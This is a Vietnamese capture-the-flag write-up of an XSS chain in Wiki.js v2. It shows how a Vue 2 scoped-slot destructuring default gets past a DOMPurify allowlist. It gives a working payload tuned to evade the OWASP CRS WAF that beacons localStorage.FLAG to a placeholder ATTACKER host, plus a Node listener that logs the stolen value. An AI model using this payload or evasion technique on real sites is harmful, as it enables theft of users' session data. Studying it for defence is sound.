# Duck Wiki


## Tóm tắt exploit chain

~~~text
Attacker HTML
  -> DOMPurify giữ tabset + v-slot:content
  -> Vue 2 runtime compiler biên dịch scoped-slot binding
  -> destructuring default thực thi JavaScript
  -> payload không bị CRS chặn
  -> bot mở trang dưới app origin
  -> localStorage.FLAG được beacon ra ngoài
~~~

## Bề mặt tấn công

Challenge gồm Wiki.js v2, proxy OWASP ModSecurity CRS 4.27 ở Paranoia Level 1 và Puppeteer bot. Bot đăng nhập bằng account assistant, đặt flag vào <code>localStorage.FLAG</code> của origin app, tạo page từ input <code>html</code>, rồi tự mở page đó.

Flag không nằm trong response public hay database có thể truy cập. Điều kiện thắng là thực thi JavaScript cùng origin với bot và gửi giá trị localStorage ra listener.

## 1. Vì sao DOMPurify không đủ

Wiki.js dùng Vue 2 full build, tức runtime compiler vẫn hoạt động. Lớp sanitizer cho phép component tabs hợp lệ:

~~~text
ADD_TAGS: [tabset, template]
ADD_ATTR: [v-pre, v-slot:tabs, v-slot:content, target]
~~~

DOMPurify chỉ đánh giá cây DOM. Sau đó Vue lại biên dịch directive được allowlist thành expression JavaScript. Vì vậy HTML sạch theo DOMPurify vẫn chưa chắc an toàn theo ngữ nghĩa Vue.

## 2. Primitive: scoped-slot destructuring default

Payload tối thiểu có hình dạng:

~~~html
<tabset>
  <template v-slot:content="{x=EVIL}"></template>
</tabset>
~~~

<code>tabset</code> gọi content slot với object rỗng <code>{}</code>. Vue biên dịch binding gần tương đương:

~~~js
function ({ x = EVIL }) {
  /* render slot */
}
~~~

Vì object không có key <code>x</code>, default expression <code>EVIL</code> được đánh giá. Đây là lý do phải dùng object destructuring:

| Binding | Kết quả |
| --- | --- |
| <code>{x=EVIL}</code> | thực thi vì <code>x</code> thiếu trong <code>{}</code> |
| <code>props=EVIL</code> | không thực thi vì function luôn nhận argument <code>{}</code> |
| <code>[x=EVIL]</code> | lỗi kiểu dữ liệu vì props là object, không phải iterable |

## 3. Xây payload exfiltration

Payload trực tiếp dùng <code>fetch()</code> hoặc quoted <code>https://</code> bị CRS nhận diện. Payload cuối dùng image GET, URL protocol-relative và string concat:

~~~html
<tabset><template v-slot:content="{x=new Image().src=&#96;//ATTACKER/img/&#96;+encodeURIComponent(localStorage.FLAG)},z"></template></tabset>
~~~

Các thay đổi có mục đích rõ ràng:

| Dấu hiệu WAF | Cách giữ nguyên hành vi |
| --- | --- |
| <code>fetch(</code>, <code>eval(</code>… | gán <code>new Image().src</code>, không gọi tên hàm bị match |
| template interpolation <code>&#36;{...}</code> | nối chuỗi bằng <code>+</code> |
| quoted URL có <code>://</code> | dùng template string và URL dạng <code>//host/path</code> |
| dấu <code>}</code> sát quote | thêm param <code>,z</code> sau destructuring object |

<code>z</code> không có default và không tác động tới execution. Nó chỉ làm payload không trúng rule phân tích chuỗi.

## 4. Listener và bằng chứng bot execution

Listener chỉ cần log request path:

~~~js
import http from "node:http";

http.createServer((req, res) => {
  res.writeHead(200, {"content-type": "image/gif"});
  res.end(Buffer.from("R0lGODlhAQABAAAAACw=", "base64"));

  const match = req.url.match(/^\/img\/(.+)$/);
  if (match) console.log(decodeURIComponent(match[1]));
}).listen(8000);
~~~

Thay <code>ATTACKER</code> trong payload bằng host listener có thể truy cập từ bot, submit qua form report, rồi chờ bot mở page. Request được ghi nhận:

~~~text
GET /img/v1t%7Bsm4rty_w1k1_duck%7D HTTP/1.1
~~~

Giải mã path URL cho kết quả flag. Request này là bằng chứng phân biệt với test local: nó xuất phát từ browser bot, mang localStorage của origin challenge.

## Flag

~~~text
v1t{sm4rty_w1k1_duck}
~~~
